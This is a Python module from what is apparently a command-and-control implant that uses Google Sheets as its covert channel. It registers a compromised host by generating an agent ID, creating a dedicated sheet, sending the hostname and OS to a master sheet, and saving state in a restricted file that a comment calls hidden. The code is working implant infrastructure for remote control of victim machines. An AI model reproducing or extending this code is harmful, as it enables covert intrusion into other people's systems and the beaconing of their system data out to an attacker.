"""
Agent registration module
Handles initial registration with master sheet and persistent state
"""
import os
import json
import platform
import socket
from pathlib import Path

import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.config import MASTER_SHEET_ID, AGENT_CREDENTIALS, AGENT_STATE_FILE
from common.utils import generate_agent_id, get_timestamp
from common.sheet_manager import MasterSheetManager, AgentSheetManager


class AgentRegistration:
    """Handles agent registration and state persistence"""

    def __init__(self):
        self.state_file = AGENT_STATE_FILE
        self.agent_id = None
        self.sheet_id = None
        self.registered = False

    def load_state(self) -> bool:
        """Load existing agent state from disk"""
        if not os.path.exists(self.state_file):
            return False

        try:
            with open(self.state_file, 'r') as f:
                state = json.load(f)
                self.agent_id = state.get('agent_id')
                self.sheet_id = state.get('sheet_id')
                self.registered = True
                print(f"[+] Loaded existing agent state: {self.agent_id}")
                return True
        except Exception as e:
            print(f"[!] Error loading state: {e}")
            return False

    def save_state(self):
        """Save agent state to disk"""
        state = {
            'agent_id': self.agent_id,
            'sheet_id': self.sheet_id,
            'registered_at': get_timestamp()
        }
        try:
            with open(self.state_file, 'w') as f:
                json.dump(state, f, indent=2)
            # Hide the file on Unix systems
            if platform.system() != 'Windows':
                os.chmod(self.state_file, 0o600)
            print(f"[+] Agent state saved")
        except Exception as e:
            print(f"[!] Error saving state: {e}")

    def get_system_info(self) -> tuple:
        """Gather system information for registration"""
        hostname = socket.gethostname()
        os_info = f"{platform.system()} {platform.release()}"
        return hostname, os_info

    def register(self) -> tuple:
        """
        Register agent with master sheet
        Returns: (agent_id, sheet_id)
        """
        # Check if already registered
        if self.load_state():
            return self.agent_id, self.sheet_id

        print("[*] First run detected - registering with C2...")

        try:
            # Generate unique agent ID
            self.agent_id = generate_agent_id()

            # Create dedicated agent sheet
            master_manager = MasterSheetManager(AGENT_CREDENTIALS, MASTER_SHEET_ID)
            sheet_title = f"Agent_{self.agent_id[:8]}"
            self.sheet_id = master_manager.create_sheet(sheet_title)

            print(f"[+] Created dedicated sheet: {self.sheet_id}")

            # Initialize agent sheet with tabs
            agent_manager = AgentSheetManager(AGENT_CREDENTIALS, self.sheet_id)
            agent_manager.initialize_agent_sheet()

            # Register in master sheet
            hostname, os_info = self.get_system_info()
            timestamp = get_timestamp()
            master_manager.register_agent(
                self.agent_id,
                self.sheet_id,
                hostname,
                os_info,
                timestamp
            )

            # Save state
            self.registered = True
            self.save_state()

            print(f"[+] Registration complete!")
            print(f"    Agent ID: {self.agent_id}")
            print(f"    Sheet ID: {self.sheet_id}")
            print(f"    Hostname: {hostname}")
            print(f"    OS: {os_info}")

            return self.agent_id, self.sheet_id

        except Exception as e:
            print(f"[!] Registration failed: {e}")
            raise

    def unregister(self):
        """Remove agent state (for testing/cleanup)"""
        if os.path.exists(self.state_file):
            os.remove(self.state_file)
            print("[+] Agent state removed")
